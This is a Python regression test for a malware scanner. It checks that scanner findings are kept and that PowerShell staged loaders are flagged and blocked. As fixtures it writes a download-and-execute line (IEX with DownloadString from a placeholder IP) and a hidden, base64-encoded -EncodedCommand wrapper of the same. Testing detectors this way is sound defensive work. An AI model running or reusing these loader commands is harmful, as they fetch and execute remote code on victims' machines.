"""verify_findings_model_bridge.py -- Pydantic FindingsDoc must not be dropped.

Regression: `_extract_findings_list()` only understood dict / list / `.findings`.
Branches that return a Pydantic `FindingsDoc` (script_auditor, magika verifier,
plugin runners) silently produced zero findings in `auto_deep_scan`.

Checked here:
  1. `_extract_findings_list()` normalises a real `FindingsDoc` to dict items.
  2. A PowerShell staged loader (`IEX ... DownloadString`) yields the high
     `script.ps1.encoded_exec` finding and verdict block via `auto_deep_scan`.
  3. A `powershell -EncodedCommand <base64>` wrapper is decoded by the fixpoint
     decomposer and the decoded child's finding surfaces on the root.
"""
import base64
import json
import os
import shutil
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

# Standalone runs must never append runtime rows to the repo latency ledger.
_ledger_env = os.environ.get("REWB_LATENCY_LEDGER") or os.environ.get("REWB_COST__LEDGER_PATH")
if not _ledger_env or not Path(_ledger_env).is_file() or Path(_ledger_env).stat().st_size == 0:
    _iso = Path(tempfile.mkdtemp(prefix="tg_verify_ledger_"))
    _src = HERE / "latency_ledger.jsonl"
    if _src.is_file():
        shutil.copy2(_src, _iso / "ledger.jsonl")
        os.environ["REWB_LATENCY_LEDGER"] = str(_iso / "ledger.jsonl")
    os.environ.setdefault("REWB_STATE_DIR", str(_iso / "state"))

import models  # noqa: E402
import universal_artifact_router as uar  # noqa: E402


def _rules(result: dict) -> list[str]:
    fi = result.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def main() -> None:
    checks: dict[str, object] = {}
    with tempfile.TemporaryDirectory(prefix="tg_model_bridge_") as tmp:
        root = Path(tmp)

        # 1. direct bridge
        doc = models.FindingsDoc(
            findings=[
                models.Finding(
                    rule="script.ps1.encoded_exec",
                    severity="high",
                    message="probe",
                    evidence={"lang": "powershell"},
                )
            ],
            authority="format",
        )
        items = uar._extract_findings_list(doc, root / "probe.ps1")
        checks["direct_bridge_count"] = len(items)
        checks["direct_bridge_rule"] = items[0].get("rule") if items else None
        checks["direct_bridge_ok"] = (
            len(items) == 1 and items[0].get("rule") == "script.ps1.encoded_exec"
        )

        # 2. plain staged loader
        plain = root / "stage.ps1"
        plain.write_text(
            "IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.77/a.ps1')\n",
            encoding="utf-8",
        )
        res_plain = uar.auto_deep_scan(str(plain), budget_s=15.0, profile="balanced")
        checks["plain_rules"] = _rules(res_plain)
        checks["plain_ok"] = (
            "script.ps1.encoded_exec" in checks["plain_rules"]
            and (res_plain.get("verdict") or {}).get("decision") == "block"
        )

        # 3. encoded wrapper -> fixpoint decomposer child re-entry
        payload = "IEX(New-Object Net.WebClient).DownloadString('http://198.51.100.77/b.ps1')"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
        wrapped = root / "wrapped.ps1"
        wrapped.write_text(
            f"powershell.exe -NoP -W Hidden -EncodedCommand {enc}\n",
            encoding="utf-8",
        )
        res_wrapped = uar.auto_deep_scan(str(wrapped), budget_s=15.0, profile="balanced")
        checks["wrapped_rules"] = _rules(res_wrapped)
        dag = res_wrapped.get("provenance_dag") or {}
        checks["wrapped_edges"] = [
            e.get("relation") for e in dag.get("edges", []) if isinstance(e, dict)
        ]
        checks["wrapped_ok"] = (
            "script.ps1.encoded_exec" in checks["wrapped_rules"]
            and (res_wrapped.get("verdict") or {}).get("decision") == "block"
            and "deobf_ps1_enc" in checks["wrapped_edges"]
        )

    gate_keys = ("direct_bridge_ok", "plain_ok", "wrapped_ok")
    print(json.dumps(checks, indent=2, ensure_ascii=False))
    print(f"\nPASS={all(checks[k] for k in gate_keys)}")


if __name__ == "__main__":
    main()
